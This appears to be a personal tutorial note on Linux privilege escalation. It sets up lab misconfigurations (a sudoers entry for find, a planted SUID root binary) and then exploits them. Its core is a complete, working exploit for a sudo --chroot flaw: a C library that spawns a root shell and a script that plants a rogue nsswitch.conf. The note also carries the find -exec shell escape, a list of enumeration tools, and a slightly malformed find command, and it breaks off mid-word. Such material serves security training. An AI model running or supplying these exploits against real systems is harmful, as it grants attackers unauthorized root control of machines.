# Using find command
Victim
```
#useradd -m -s /bin/bash student
#passwd student
#apt install openssh-server -y
#systemctl enable --now ssh
#echo "student ALL=(ALL) NOPASSWD: /usr/bin/find" > /etc/sudoers.d/student
```

Attacker
```
ssh student@victim's_IP
sudo -l
find . -exec /bin/bash \; -quit (You can get the command using gtfobins.org)
```

# Using sudo
1.9.14 through 1.9.17 is vulnerable sudo versions
**PoC:**
The abused behavior is if you Hand him a stack of paperwork you wrote yourself, with an instruction buried inside that reads "give this person the master key," and because he is still holding that key while he reads, he follows the instruction before he ever reaches the part where he should have turned you away. 
The abused option is --chroot, short form -R. Normally --chroot tells sudo to treat a named directory as the fake root of the filesystem, The flaw is one of ordering: sudo resolves paths inside that user-controlled fake root before it checks the sudoers policy that should authorize the request.
**Exploitation Logic:**
An attacker builds a fake root directory, then plants a malicious nsswitch.conf inside it. That file normally lives in /etc and tells the system where to look up users, groups, and hosts. The rogue copy points those lookups at an attacker-supplied shared object. When sudo resolves paths against the fake root, it loads that library as root and runs the attacker's code. No sudoers entry required, which is why the sudo -l refusal above is irrelevant.
**Exploitation:**
Create the two files with the following content, on a normal user's home directory.
library.c
```
#include <stdlib.h>
#include <unistd.h>
__attribute__((constructor)) void woot(void) {
    setreuid(0,0);
    setregid(0,0);
    chdir("/");
    execl("/bin/bash", "/bin/bash", NULL);
}
```
exploit.sh
```
#!/bin/bash
SRC_DIR=$(dirname "$(readlink -f "$0")")
STAGE=$(mktemp -d /tmp/sudowoot.XXXXXX)
cd "$STAGE" || exit 1
mkdir -p woot/etc libnss_
cp /etc/group woot/etc/group
echo "passwd: /woot1337" > woot/etc/nsswitch.conf
gcc -shared -fPIC -Wl,-init,woot -o libnss_/woot1337.so.2 "$SRC_DIR/library.c"
sudo -R woot woot
```
Run using $./exploit.sh


# Using SUID
On Victim's Machine
#vim /tmp/rootbash.c
```
#include <unistd.h>
#include <stdlib.h>

int main() { 
    setuid(0); 
    system("/bin/bash");
    return 0;
}
```
#gcc /tmp/rootbash.c -o /usr/local/bin/rootbash
#chmod u+s /usr/local/bin/rootbash

On Attacker's Machine
ssh username@Victim's_IP
find -la -perm -4000 -type
/usr/local/bin/rootbash

# Linux Enumeration Tools:
- LinPeas: https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/linPEAS
- LinEnum: https://github.com/rebootuser/LinEnum
- LES (Linux Exploit Suggester): https://github.com/mzet-/linux-exploit-suggester
- Linux Smart Enumeration: https://github.com/diego-treitos/linux-smart-enumeration
- Linux Priv Checker: https://github.com/linted/linuxprivchecker

Unless a single vulnerability leads to a root shell, the privilege escalation process will rely on misconfigurations and lax permissions.

## Kernel exploit methodology is simple
1. Identify the kernel version
2. Search and find an exploit code for the kernel version of the target system
3. Run the exploi


